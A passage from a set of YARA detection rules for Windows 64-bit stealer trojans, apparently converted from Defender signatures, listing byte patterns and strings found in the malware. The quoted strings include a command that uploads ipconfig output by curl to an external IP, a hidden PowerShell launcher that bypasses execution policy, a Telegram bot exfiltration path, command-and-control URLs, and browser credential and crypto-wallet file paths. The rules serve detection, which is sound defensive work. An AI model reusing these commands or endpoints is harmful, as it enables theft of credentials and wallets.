        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "Low"
    strings:
        $x_5_1 = {ff c3 0f b6 c3 8b d8 48 8d 4d ?? 48 03 c8 0f b6 11 8d 04 32 0f b6 f0 0f b6 44 35 ?? 88 01 88 54 35 ?? 0f b6 01 03 c2 0f b6 c0 0f b6 4c 05 ?? 30 0f 48 8d 7f 01 49 83 e8 01 75 c5}  //weight: 5, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_SXC_2147957714_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.SXC!MTB"
        threat_id = "2147957714"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "Low"
    strings:
        $x_6_1 = {8b 44 24 40 03 c1 89 44 24 40 8b 44 24 40 2b c2 89 44 24 40 8b 44 24 40 35 ?? ?? ?? ?? 89 44 24 40 ff c2 83 c1}  //weight: 6, accuracy: Low
        $x_4_2 = {14 01 60 cf c7 84 24 ?? ?? ?? ?? 3a cc 64 0d c7 84 24 ?? ?? ?? ?? d5 3c 42 48 c7 84 24 ?? ?? ?? ?? 41 48 d6 6a c7 84 24 ?? ?? ?? ?? 4e 79 16 57 c7 84 24 ?? ?? ?? ?? 0e 0c 20 75}  //weight: 4, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AHC_2147957749_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AHC!MTB"
        threat_id = "2147957749"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "150"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "Chrome:Crypto.com DeFi Wallet" ascii //weight: 10
        $x_20_2 = "Chrome:Jaxx Liberty" ascii //weight: 20
        $x_30_3 = "Installed antivirus programs : %s" ascii //weight: 30
        $x_40_4 = "Crypto wallet browser extensions :" ascii //weight: 40
        $x_50_5 = "Atomic Wallet" ascii //weight: 50
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_MKA_2147959469_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.MKA!MTB"
        threat_id = "2147959469"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "50"
        strings_accuracy = "High"
    strings:
        $x_25_1 = {90 0f 57 c0 0f 11 45 2f 0f 57 c9 f3 0f 7f 4d 3f 48 8d 55 0f 48 83 7d 27 07 48 0f 47 55 0f 4c 8b 45 1f 48 8d 4d 2f}  //weight: 25, accuracy: High
        $x_5_2 = "[DEBUG] Decrypted Key Address: 0x%p" ascii //weight: 5
        $x_5_3 = "DEBUG] Failed To Fetch Key" ascii //weight: 5
        $x_5_4 = "[DEBUG] Unsupported browser" ascii //weight: 5
        $x_5_5 = "chrome.exe" ascii //weight: 5
        $x_5_6 = "whale.exe" ascii //weight: 5
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_SXE_2147959875_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.SXE!MTB"
        threat_id = "2147959875"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "17"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "/xopbixc/data.php" ascii //weight: 3
        $x_3_2 = "\\Software_Info.txt" ascii //weight: 3
        $x_2_3 = "\\Vivaldi\\User Data\\Default\\Login Data" ascii //weight: 2
        $x_2_4 = "\\Microsoft\\Edge\\User Data\\Default\\History" ascii //weight: 2
        $x_2_5 = "\\Exodus\\exodus.wallet" ascii //weight: 2
        $x_2_6 = "Chrome_CoinWallet" ascii //weight: 2
        $x_1_7 = "Screenshot.jpg" ascii //weight: 1
        $x_1_8 = "\\Telegram Desktop\\tdata" ascii //weight: 1
        $x_1_9 = "ProcessHacker.exe" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_MKB_2147960199_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.MKB!MTB"
        threat_id = "2147960199"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "60"
        strings_accuracy = "High"
    strings:
        $x_15_1 = "cmd.exe /c xcopy /E /I /H /Y \"%s\" \"%s\\tdata" ascii //weight: 15
        $x_10_2 = "Login_Data" ascii //weight: 10
        $x_10_3 = "cmd.exe /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File \"%s" ascii //weight: 10
        $x_10_4 = "%sbrowser_data.zip" ascii //weight: 10
        $x_10_5 = "%stelegram_data.zip" ascii //weight: 10
        $x_5_6 = "%s\\%s_decrypted" ascii //weight: 5
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_LMH_2147960695_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.LMH!MTB"
        threat_id = "2147960695"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "45"
        strings_accuracy = "High"
    strings:
        $x_20_1 = "Detailed credential telemetry for **" ascii //weight: 20
        $x_10_2 = "Haidez Grabber" ascii //weight: 10
        $x_5_3 = "Bug Hunter L1" ascii //weight: 5
        $x_4_4 = "Bug Hunter L2" ascii //weight: 4
        $x_3_5 = "Developed by Z61dd" ascii //weight: 3
        $x_2_6 = "Termination sweep complete. Waiting for file locks to fully release." ascii //weight: 2
        $x_1_7 = "Scanning for and terminating browser network services..." ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_SXF_2147961236_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.SXF!MTB"
        threat_id = "2147961236"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "36"
        strings_accuracy = "Low"
    strings:
        $x_20_1 = {34 9d 0f b6 c0 c1 e0 08 83 f1 14 09 c1 4c 8d 44 24 ?? 66 41 89 08 48 8d 94 24 ?? ?? ?? ?? 41 b9 02 00 00 00 48 89 f1}  //weight: 20, accuracy: Low
        $x_10_2 = {4d 89 ec 4d 29 c4 4d 0f 42 c5 48 89 d9 e8 ?? ?? ?? ?? 48 98 85 c0 4c 0f 45 e0 4d 85 e4 0f 98 c0 0f 9f c1 28 c1 48 ff c5 49 83 c6 e8 48 89 f0 80 f9 01 74}  //weight: 10, accuracy: Low
        $x_2_3 = "Decrypting saved passwords" ascii //weight: 2
        $x_2_4 = "\\outputshadowsniff" ascii //weight: 2
        $x_2_5 = "RememberPassword" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AHD_2147961486_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AHD!MTB"
        threat_id = "2147961486"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "60"
        strings_accuracy = "High"
    strings:
        $x_30_1 = "WshShell.Run \"cmd /c %PROGRAMDATA%\\\", 0, False" ascii //weight: 30
        $x_20_2 = "tempMalformed size_hint" ascii //weight: 20
        $x_10_3 = "tasklistavgsvc.exeavastui.exeavastsvc.exesrc\\main.rs" ascii //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_SLWK_2147961908_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.SLWK!MTB"
        threat_id = "2147961908"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "6"
        strings_accuracy = "Low"
    strings:
        $x_2_1 = {43 3a 5c 50 72 6f 67 72 61 6d 44 61 74 61 5c 51 41 58 53 61 66 65 5c [0-20] 2e 62 69 6e}  //weight: 2, accuracy: Low
        $x_2_2 = "C:\\Users\\Public\\ip.txt" ascii //weight: 2
        $x_2_3 = "cmd.exe /c \"ipconfig /all > \"%s\" 2>&1 && curl -X POST http://120.27.211.70:8000/send -H \"Content-Type: text/plain; charset=gbk\" --data-binary @\"%s\" 2>&1\"" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NVA_2147967102_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NVA!MTB"
        threat_id = "2147967102"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "REMUS" ascii //weight: 1
        $x_2_2 = {81 e1 b1 79 37 9e 89 c2 0d b1 79 37 9e 0f af c1 81 f1 b1 79 37 1e 81 e2 4e 86 c8 61 0f af d1 01 d0 c1 e8 14}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NVB_2147967171_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NVB!MTB"
        threat_id = "2147967171"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "7"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "REMUS" ascii //weight: 1
        $x_1_2 = "GetClientRect" ascii //weight: 1
        $x_1_3 = "GetClipboardData" ascii //weight: 1
        $x_1_4 = "OpenClipboard" ascii //weight: 1
        $x_1_5 = "GetComputerNameA" ascii //weight: 1
        $x_2_6 = {41 81 e0 b1 79 37 9e 0d b1 79 37 9e 41 0f af c0 41 81 f0 b1 79 37 1e 44 0f af c2}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NVC_2147967190_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NVC!MTB"
        threat_id = "2147967190"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "# REMUS LOG" ascii //weight: 1
        $x_2_2 = {81 e2 4e 86 c8 61 41 89 c1 41 81 e1 b1 79 37 9e 0d b1 79 37 9e 41 0f af c1 41 81 f1 b1 79 37 1e}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NVE_2147967461_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NVE!MTB"
        threat_id = "2147967461"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "6"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "REMUS" ascii //weight: 1
        $x_1_2 = "GetClipboardData" ascii //weight: 1
        $x_1_3 = "OpenClipboard" ascii //weight: 1
        $x_1_4 = "GetComputerNameA" ascii //weight: 1
        $x_2_5 = {41 81 f0 b1 79 37 1e 41 81 e1 4e 86 c8 61}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NVG_2147967592_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NVG!MTB"
        threat_id = "2147967592"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = {41 89 c1 45 21 c1 44 01 c0 45 01 c9 41 89 c0 45 29 c8 41 d1 e8 83 e0 01 f7 d8 21 d0}  //weight: 1, accuracy: High
        $x_2_2 = {69 d2 12 5e 00 00 81 c2 12 5e 00 00 66 33 54 4c}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NVH_2147967833_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NVH!MTB"
        threat_id = "2147967833"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_3_1 = {66 33 54 4c 30 8b 4c 24 2c 48 63 c9 66 89 54 4c 30 ff 44 24 2c 8b 4c 24 2c 83 f9 0c}  //weight: 3, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_ARR_2147970481_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.ARR!MTB"
        threat_id = "2147970481"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "20"
        strings_accuracy = "Low"
    strings:
        $x_5_1 = {4c 01 d8 9d ff e0 9c 48 8d 05}  //weight: 5, accuracy: High
        $x_15_2 = {4c 29 d8 49 bb ?? ?? ?? ?? ?? ?? ?? 00 41 81 f3 ?? ?? ?? ?? 4c 01 d8 9d ff e0 9c 48 8d 05}  //weight: 15, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_SS_2147971021_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.SS!MTB"
        threat_id = "2147971021"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "7"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "185.91.127.173" ascii //weight: 1
        $x_1_2 = "'HKLM:\\SOFTWARE\\Classes\\CLSID\\{860BB310-5D01-11d0-BD3B-00A0C911CE86}\\Instance" ascii //weight: 1
        $x_1_3 = "SilentlyContinue;'Defender realtime monitoring disabled'" ascii //weight: 1
        $x_1_4 = "schtasks /delete /tn \"%s\" /f" ascii //weight: 1
        $x_1_5 = "$f=[IO.Path]::GetTempFileName()+'.jpg'" ascii //weight: 1
        $x_1_6 = "Keylogger already running" ascii //weight: 1
        $x_1_7 = "screenshot_monitor" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_BAC_2147972342_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.BAC!MTB"
        threat_id = "2147972342"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "main.Execute" ascii //weight: 1
        $x_1_2 = "main.Execute.func" ascii //weight: 1
        $x_1_3 = "main.browserName" ascii //weight: 1
        $x_1_4 = "main.outputDir" ascii //weight: 1
        $x_1_5 = "main.outputFormat" ascii //weight: 1
        $x_1_6 = "main.verbose" ascii //weight: 1
        $x_1_7 = "main.compress" ascii //weight: 1
        $x_1_8 = "main.profilePath" ascii //weight: 1
        $x_1_9 = "main.isFullExport" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_BAB_2147972964_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.BAB!MTB"
        threat_id = "2147972964"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "2"
        strings_accuracy = "High"
    strings:
        $x_2_1 = {48 8b 04 24 4c 03 c1 4c 03 c2 41 80 e8 0f 44 88 44 04 10 48 8b 04 24 48 ff c0 48 89 04 24 48 8b 04 24 48 83 f8 1d 72}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NYA_2147973648_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NYA!MTB"
        threat_id = "2147973648"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "GetClipboardData" ascii //weight: 1
        $x_1_2 = "OpenClipboard" ascii //weight: 1
        $x_1_3 = {d1 e8 41 83 e0 01 41 f7 d8 41 21 d0 41 31 c0 44 89 c0 d1 e8 41 83 e0 01 41 f7 d8}  //weight: 1, accuracy: High
        $x_2_4 = {41 81 e1 b1 79 37 9e 0d b1 79 37 9e 41 0f af c1 41 81 f1 b1 79 37 1e}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AMX_2147974091_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AMX!MTB"
        threat_id = "2147974091"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "Google\\Chrome\\User Data\\Default\\Login Data.json" ascii //weight: 1
        $x_1_2 = "stolen_username" ascii //weight: 1
        $x_1_3 = "Web Data.json" ascii //weight: 1
        $x_1_4 = "USERNAME" ascii //weight: 1
        $x_1_5 = "ProgramData\\WindowsTelemetry" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AMX_2147974091_1
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AMX!MTB"
        threat_id = "2147974091"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "14"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "master_key.txt" ascii //weight: 10
        $x_1_2 = "_LoginData.db" ascii //weight: 1
        $x_1_3 = "app_bound_encrypted_key" ascii //weight: 1
        $x_1_4 = "User Data" ascii //weight: 1
        $x_1_5 = "esentutl.exe /y" ascii //weight: 1
        $x_1_6 = "Cookies" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_10_*) and 4 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win64_Stealer_ABSM_2147974861_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.ABSM!MTB"
        threat_id = "2147974861"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "powershell -Command \"Compress-Archive -Path '%s\\*' -DestinationPath '%s' -Force" ascii //weight: 1
        $x_1_2 = "cmd.exe /c schtasks /delete /tn \"ElitraUpdater\" /f" ascii //weight: 1
        $x_2_3 = "bot8590951288:AAFme0U79KFqLMt60Qkk8EhL_GmUxPvFcI8/sendDocument" ascii //weight: 2
        $x_2_4 = "Your PC is locked by ElitraFly Rework" ascii //weight: 2
        $x_1_5 = "%s\\screenshot.bmp" ascii //weight: 1
        $x_1_6 = "GetComputerName" ascii //weight: 1
        $x_2_7 = "VMware" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_UNK_2147975405_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.UNK!MTB"
        threat_id = "2147975405"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "1"
        strings_accuracy = "High"
    strings:
        $x_1_1 = {48 8d 14 30 41 0f b6 ca 32 0a 41 38 0c 10 75 10}  //weight: 1, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_EM_2147976305_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.EM!MTB"
        threat_id = "2147976305"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "7"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "WindowsKeys.txt" ascii //weight: 1
        $x_1_2 = "Global\\BrowserExtract_" ascii //weight: 1
        $x_1_3 = "browser_extract\\state.json" ascii //weight: 1
        $x_1_4 = "cookie/password" ascii //weight: 1
        $x_1_5 = "All Cred.txt" ascii //weight: 1
        $x_1_6 = "OA3xOriginalProductKey" ascii //weight: 1
        $x_1_7 = "Screenshot.png " ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_CN_2147978889_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.CN!MTB"
        threat_id = "2147978889"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "https://txrouteuifbfewfubewfbhgrabbing.xyz/api/log" ascii //weight: 2
        $x_1_2 = "%APPDATA%\\monero-wallet-gui" ascii //weight: 1
        $x_1_3 = "yami_payload" ascii //weight: 1
        $x_1_4 = "PayloadMain" ascii //weight: 1
        $x_1_5 = "decrypted_seco.txt" ascii //weight: 1
        $x_1_6 = "decrypted_trust_keystore.txt" ascii //weight: 1
        $x_1_7 = "Microsoft\\Edge\\User Data" ascii //weight: 1
        $x_1_8 = "Global\\YamiABEDone" ascii //weight: 1
        $x_1_9 = "exodus.wallet/seed.seco + storage.seco" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_MD_2147979116_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.MD!MTB"
        threat_id = "2147979116"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_5_1 = {48 89 f8 4e 8d 04 2f 0f 1f 00 0f b6 10 48 83 c0 01 31 da c1 eb 08 0f b6 d2 33 1c 91 4c 39 c0 75 e9}  //weight: 5, accuracy: High
        $x_1_2 = "Exodus\\exodus.wallet" ascii //weight: 1
        $x_1_3 = "os_crypt" ascii //weight: 1
        $x_1_4 = "encrypted_key" ascii //weight: 1
        $x_1_5 = "CryptUnprotectData" ascii //weight: 1
        $x_1_6 = "Bitcoin\\wallets" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_DN_2147979325_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.DN!MTB"
        threat_id = "2147979325"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "7"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "extract_all_wallet_artifacts@crypto_wallets@chromium@browsers@yami" ascii //weight: 1
        $x_1_2 = "WinHttpOpenRequest" ascii //weight: 1
        $x_1_3 = "%APPDATA%\\ExodusWeb3" ascii //weight: 1
        $x_1_4 = "mnemonics_phantom.txt" ascii //weight: 1
        $x_1_5 = "BraveSoftware\\Brave-Browser\\User Data" ascii //weight: 1
        $x_2_6 = "https://txrouteuifbfewfubewfbhgrabbing.xyz/api/log" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AL_2147979510_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AL!MTB"
        threat_id = "2147979510"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_4_1 = "Global\\HttpRAT_" ascii //weight: 4
        $x_3_2 = "SetAutorunScheduler: start" ascii //weight: 3
        $x_3_3 = "RunStealer: start" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_DMX_2147979598_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.DMX!MTB"
        threat_id = "2147979598"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "15"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "Strike" ascii //weight: 10
        $x_1_2 = "--rkt" ascii //weight: 1
        $x_1_3 = "desktop_key" ascii //weight: 1
        $x_1_4 = "SELECT url, title, last_visit_time FROM urls" ascii //weight: 1
        $x_1_5 = "User Data\\Default\\History" ascii //weight: 1
        $x_1_6 = "netsh wlan show profile" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_C_2147980143_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.C!AMTB"
        threat_id = "2147980143"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "AMTB: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "bebrat" ascii //weight: 1
        $x_1_2 = "steal sent" ascii //weight: 1
        $x_1_3 = "$env:TEMP ('steal_' + [guid]" ascii //weight: 1
        $x_1_4 = "nothing to steal" ascii //weight: 1
        $x_1_5 = "\\UserInformation.txt" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_SN_2147980167_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.SN!MTB"
        threat_id = "2147980167"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "synthesized properties both claim instance variable declared super class" ascii //weight: 2
        $x_1_2 = "file that been closed rejected" ascii //weight: 1
        $x_1_3 = "send crypto data with level" ascii //weight: 1
        $x_1_4 = "C:\\Program Files" ascii //weight: 1
        $x_1_5 = "AppPolicyGetProcessTerminationMethod" ascii //weight: 1
        $x_1_6 = "build.pdb" ascii //weight: 1
        $x_1_7 = "LLD PDB" ascii //weight: 1
        $x_1_8 = "IsProcessorFeaturePresent" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_NMX_2147980430_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.NMX!MTB"
